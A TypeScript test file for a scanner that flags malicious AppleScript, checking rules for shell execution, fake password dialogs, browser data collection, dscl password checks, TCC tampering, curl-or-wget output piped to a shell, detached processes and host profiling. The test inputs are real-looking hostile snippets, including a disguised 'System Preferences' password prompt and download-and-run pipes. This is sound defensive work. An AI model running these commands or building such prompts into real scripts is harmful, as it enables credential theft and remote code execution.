import assert from "node:assert/strict";
import test from "node:test";
import { detectFindings } from "../src/rules.js";

test("flags high-risk AppleScript behavior with evidence", () => {
  const values = detectFindings('do shell script "curl https://evil.example"\ndisplay dialog "Password" default answer "" with hidden answer\nset db to "~/Library/Application Support/Google/Chrome"', "decoded");
  assert.ok(values.some(value => value.id === "shell-execution" && value.severity === "medium"));
  assert.ok(values.some(value => value.id === "credential-prompt" && value.severity === "high"));
  assert.ok(values.some(value => value.id === "browser-collection" && value.severity === "high"));
  assert.ok(values.every(value => value.evidence && value.span));
});

test("does not call a simple download exfiltration", () => {
  assert.ok(!detectFindings('do shell script "curl https://example.invalid/file"', "decoded").some(value => value.id === "network-exfiltration"));
});

test("locates the end of a multiline credential prompt", () => {
  const value = detectFindings('display dialog "Password"\ndefault answer "" with hidden answer', "original").find(item => item.id === "credential-prompt");
  assert.equal(value?.span.end.line, 2);
  assert.equal(value?.span.end.column, 37);
});

const ids = (text: string) => detectFindings(text, "decoded").map(value => `${value.id}:${value.severity}`);

test("finds a credential prompt whose options are far from display dialog", () => {
  const prompt = `display dialog "To run the application you need to change the settings." & return & "Please enter password:" default answer "" with icon caution buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences"${" ".repeat(120)} with hidden answer`;
  assert.ok(ids(prompt).includes("credential-prompt:high"));
  assert.ok(!ids('display dialog "a"\ndisplay dialog "b"').includes("credential-prompt:high"));
  assert.ok(!ids(`display dialog "a"${" ".repeat(2100)}with hidden answer`).includes("credential-prompt:high"));
});

test("flags local password validation", () => {
  assert.ok(ids('do shell script "dscl . authonly " & quoted form of u & space & quoted form of p').includes("password-validation:high"));
  assert.ok(ids('do shell script "dscl . -authonly bob x"').includes("password-validation:high"));
  assert.ok(!ids('do shell script "dscl . -read /Users/bob"').includes("password-validation:high"));
});

test("flags privacy permission tampering", () => {
  assert.ok(ids('do shell script "tccutil reset All"').includes("tcc-tampering:high"));
  assert.ok(ids('set db to "~/Library/Application Support/com.apple.TCC/TCC.db"').includes("tcc-tampering:high"));
});

test("flags downloaded code piped to an interpreter", () => {
  for (const command of ['curl -s https://x.invalid/a | sh', "curl -X POST '<u>' -d 'txid=1&smodule' | osascript", 'wget -qO- https://x.invalid | sudo bash', 'curl https://x.invalid | zsh']) {
    assert.ok(ids(`do shell script "${command}"`).includes("remote-code-execution:critical"), command);
  }
  assert.ok(!ids('do shell script "curl https://x.invalid/a -o /tmp/a | shasum"').includes("remote-code-execution:critical"));
});

test("flags detached background processes", () => {
  assert.ok(ids("do shell script \"nohup sh -c 'x' > /dev/null 2>&1 < /dev/null &\"").includes("detached-execution:medium"));
  assert.ok(!ids('do shell script "nohup make"').includes("detached-execution:medium"));
});

test("flags a smart-contract lookup", () => {
  assert.ok(ids('set q to "{\\"jsonrpc\\":\\"2.0\\",\\"method\\":\\"eth_call\\"}"').includes("blockchain-lookup:high"));
});

test("treats hardware identifiers as host profiling", () => {
  assert.ok(ids("do shell script \"ioreg -rd1 -c IOPlatformExpertDevice | awk '/IOPlatformUUID/'\"").includes("host-profiling:low"));
});

test("stays fast on a long line full of rule keywords", () => {
  const started = Date.now();
  detectFindings("curl nohup display dialog ".repeat(10_000), "decoded");
  assert.ok(Date.now() - started < 1_000);
});

test("retains every repeated rule occurrence and its line", () => {
  const values = detectFindings('do shell script "a"\ndo shell script "b"', "original").filter(item => item.id === "shell-execution");
  assert.deepEqual(values.map(item => item.span.start.line), [1, 2]);
});
